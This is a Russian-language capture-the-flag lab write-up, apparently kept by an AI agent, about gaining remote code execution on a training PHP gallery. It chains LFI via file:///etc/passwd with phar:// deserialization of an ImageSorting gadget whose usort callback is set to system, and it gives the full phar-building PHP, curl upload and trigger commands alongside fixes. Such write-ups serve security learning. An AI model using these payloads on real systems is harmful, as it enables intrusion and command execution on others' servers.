# [web-8] RCE gallery.edu.stf (.236) — phar-десериализация → usort → system

**Дата:** 01.01.2027 (Пт, неделя 3)
**Задача:** [web-8] RCE на узле gallery.edu.stf (10.124.1.236). Сложность — низкая, до 50 баллов.
**Результат:** ✅ **RCE `www-data` → флаг `/home/rceflag` получен. +50 баллов.**

---

## 1. Разведка

| Что | Значение |
|---|---|
| IP | 10.124.1.236 |
| Веб-сервер | Apache 2.4.29 (Ubuntu 18.04) |
| Порт 80 | Галерея: загрузка картинок файлом **или по URL** (`imageURL`) |
| Точка входа | `POST /ajax.php`, `action=uploadImage` / `action=getImageList` |

**Страница** — форма `uploadImage` + JS-листинг: `POST ajax.php action=getImageList` возвращает
JSON `[[имя_файла, mtime], ...]`.

**Подсказки (3 шт., `http://10.127.2.150/edu/web/8/1/<N>-ru.html`)** — сразу указали цепочку:
1. `copy()` без фильтрации: `imageURL=file:///etc/passwd` → файл копируется в `images/*.txt` и читается.
   Подсказка прямо перечислила payload'ы: `file:///etc/passwd`, `./ajax.php`, `./classes.php`.
2. `ImageSorting::__destruct()` перезаписывает `$ImageArr` и `$SortFunc`, которые уходят в `usort()`.
   Читаем `classes.php`, собираем **phar** с объектом, у которого `$SortFunc` = что-то опасное.
3. Собрать phar, залить через URL-загрузку, `$SortFunc = system` → выполнение команд.

## 2. Чтение исходников (LFI через `copy()`)

```bash
curl -s -X POST http://10.124.1.236/ajax.php \
  -d 'action=uploadImage' --data-urlencode 'imageURL=file:///etc/passwd'
# -> /images/946d1d5ebe0034790afc9c47390fbe802cf823.txt
```

Так же прочитаны `/var/www/html/ajax.php` и `/var/www/html/classes.php`.

### `UploadImageByURL::upload()` — ключ к десериализации

```php
public $ImageUrl;
function upload(){
    $extArray = array("jpg","jpeg","png","gif");
    $ImageExt = pathinfo($this->ImageUrl)["extension"];
    if(in_array($ImageExt, $extArray)){ ... copy(...); }
    else {
        $ImageExt = "txt";
        // ↓ ВОТ ТОЧКА ВХОДА: md5_file() на phar://-URL десериализует метаданные
        $ImageName = "/images/".bin2hex(random_bytes(3)).md5_file($this->ImageUrl).".".$ImageExt;
        copy($this->ImageUrl, $_SERVER["DOCUMENT_ROOT"].$ImageName);
    }
    print_r($ImageName);
}
```

`md5_file('phar:///.../file.txt')` — файловая операция над phar-потоком → **десериализация
метаданных phar** (классика, PHP < 8.0 без условия `phar.readonly`/`phar.require_hash` не мешает).

### `ImageSorting::__destruct()` — где выполняется код

```php
class ImageSorting{
    public $ImageArr = Array();
    public $SortFunc = "compareByAge";
    function __destruct(){
        $ImageArr = $this->ImageArr;
        $SortFunc = $this->SortFunc;
        ...
        usort($ImageArr, $SortFunc);   // ← $SortFunc = "system"
        print_r(json_encode($ImageArr));
    }
}
```

`usort($arr, "system")` → для каждого элемента вызывает `system($cmd, $result_code)`.
Warning про `$result_code` by reference есть, но **команда выполняется** (проверено локально на PHP 8.4).

## 3. Эксплуатация

**Шаг 1 — собрать phar** (локально, `phar.readonly=0`):

```php
class ImageSorting{ public $ImageArr = Array(); public $SortFunc = "compareByAge"; }

$o = new ImageSorting();
$o->ImageArr = array($cmd, $cmd);   // оба элемента = команда (usort вызывает компаратор 2+ раз)
$o->SortFunc = "system";

$p = new Phar('/tmp/g236.phar');
$p->addFromString('x.txt', 'x');
$p->setStub("<?php __HALT_COMPILER(); ?>");
$p->setMetadata($o);                // метадата = сериализованный ImageSorting
```

```bash
php -d phar.readonly=0 build_phar.php '/home/rceflag'
```

**Шаг 2 — залить phar как `.txt`** (через `$_FILES`, не через URL — чтобы файл лежал в `images/`):

```bash
curl -s -X POST http://10.124.1.236/ajax.php \
  -F 'action=uploadImage' -F 'image=@/tmp/g236.phar;filename=shell.txt;type=text/plain'
# -> /images/f940c252bcd61626.txt   (не-картинка → расширение .txt)
```

**Шаг 3 — триггер**: отдать этот путь как `phar://` в `imageURL`:

```bash
curl -s -X POST http://10.124.1.236/ajax.php \
  -d 'action=uploadImage' \
  --data-urlencode 'imageURL=phar:///var/www/html/images/f940c252bcd61626.txt'
```

Ответ: `<ФЛАГ: см. _SPRINT/.ai-out/flags-new.txt>` + JSON-хвост от `__destruct` — **RCE от `www-data`**.

Флаг: `/home/rceflag` (SUID root, `-rwsr-xr-x`). Флаг — в `.ai-out/flags-new.txt` (не в git).

## 4. Цепочка целиком

```
POST ajax.php action=uploadImage imageURL=file:///...   →  copy() без фильтрации = LFI (чтение исходников)
POST ajax.php image=@phar.txt                            →  phar кладётся в images/ как .txt
POST ajax.php imageURL=phar:///var/www/html/images/x.txt →  md5_file() → десериализация метадаты
                                                            →  ImageSorting::__destruct()
                                                            →  usort($ImageArr, "system")
                                                            →  RCE www-data → /home/rceflag
```

## 5. Почему это работает (корень проблемы)

1. **`copy()`/`md5_file()` по пользовательскому URL без белого списка схем и путей** —
   `file://` даёт чтение любых файлов, `phar://` даёт десериализацию.
2. **Деструктор с побочным эффектом**: `__destruct()` доверяет своим свойствам и передаёт
   `$SortFunc` в `usort()`. `usort` принимает **имя функции** — а среди имён есть `system`.
3. **Класс с опасными свойствами доступен для десериализации** (autoload + `classes.php`),
   т.е. есть готовый «гаджет».

## 6. Фикс (что писать в отчёте)

**PHP (первоисточник):**
- Не принимать URL от пользователя для файловых операций. Если приём по URL обязателен —
  **белый список**: `https://` + список доменов, запрет `file://`, `phar://`, `php://`, `data://`.
  Проверять `parse_url()['scheme']` до любой операции.
- Не вызывать `md5_file()`/`copy()` по сырому вводу: сначала скачать в temp-файл через HTTP-клиент
  с таймаутом и лимитом размера, потом работать с локальным путём.
- **Убрать `usort()` с пользовательским именем функции.** Валидировать `$SortFunc` по белому списку
  (`compareByName`, `compareByAge`) или вообще заменить на `match/switch` с явными вызовами.
- Деструктор не должен иметь побочных эффектов: логику сортировки/вывода вызывать явно.
- `phar.readonly=1` (по умолчанию), `phar.require_hash=1`, `allow_url_fopen=Off` —
  снижает поверхность, но **не заменяет** белый список.
- `open_basedir` на `DOCUMENT_ROOT` + `/tmp`, запрет записи в `images/` исполняемых расширений.

**Веб-сервер:** запретить исполнение PHP в `/images/` (`php_flag engine off` / `RemoveHandler`),
`Options -ExecCGI`.

## 7. Чему научился

- **`md5_file()`/`file_exists()`/`copy()` по `phar://` — точка десериализации**, даже если
  «десериализации» в коде нет вообще. Классический phar-гаджет: ищи класс с `__destruct`/`__wakeup`,
  у которого свойства попадают в опасный вызов.
- **`usort`/`uasort`/`array_filter` принимают имя функции строкой** — если оно из объекта,
  это RCE через `system`/`passthru`. Warning про `$result_code` не мешает выполнению.
- **Самоудаляющийся phar — удобная уборка стенда:** команда `find ... -delete` внутри метадаты
  удаляет и сам залитый phar-файл, стенд возвращается в исходное состояние без ручного `rm`.
- **Подсказки платформы — это карта, а не ответ.** Здесь они прямо перечислили payload'ы,
  но всё равно надо было прочитать `classes.php`, чтобы понять, *почему* `$SortFunc="system"`
  и какой именно массив подсунуть (`array($cmd,$cmd)`).

## 8. Артефакты (в `.ai-out/`, gitignored)

| Файл | Что |
|---|---|
| `hints236.sh`, `hint236.txt`, `h8_1_*.html` | 3 подсказки задания |
| `g236_s1.sh` | разведка + проверка `imageURL=file:///etc/passwd` |
| `g236_s2.sh`, `g236_ajax.txt`, `g236_classes.txt` | чтение исходников |
| `g236_build_phar.php` | сборка phar с метадатой `ImageSorting` |
| `g236_s3.sh` | заливка phar + триггер `phar://` |
| `g236_test_usort.php` | локальная проверка `usort(..., 'system')` |
| `g236_cleanup*.sh` | уборка стенда (самоудаляющийся phar) |
| `flags-new.txt` | флаг (не в git) |

**Стенд чист:** все созданные `.txt` удалены (самоудаляющийся phar), `getImageList` в исходном
виде (9 картинок). Проверено: `/images/bb641ba5a13911c3.txt` → 404.
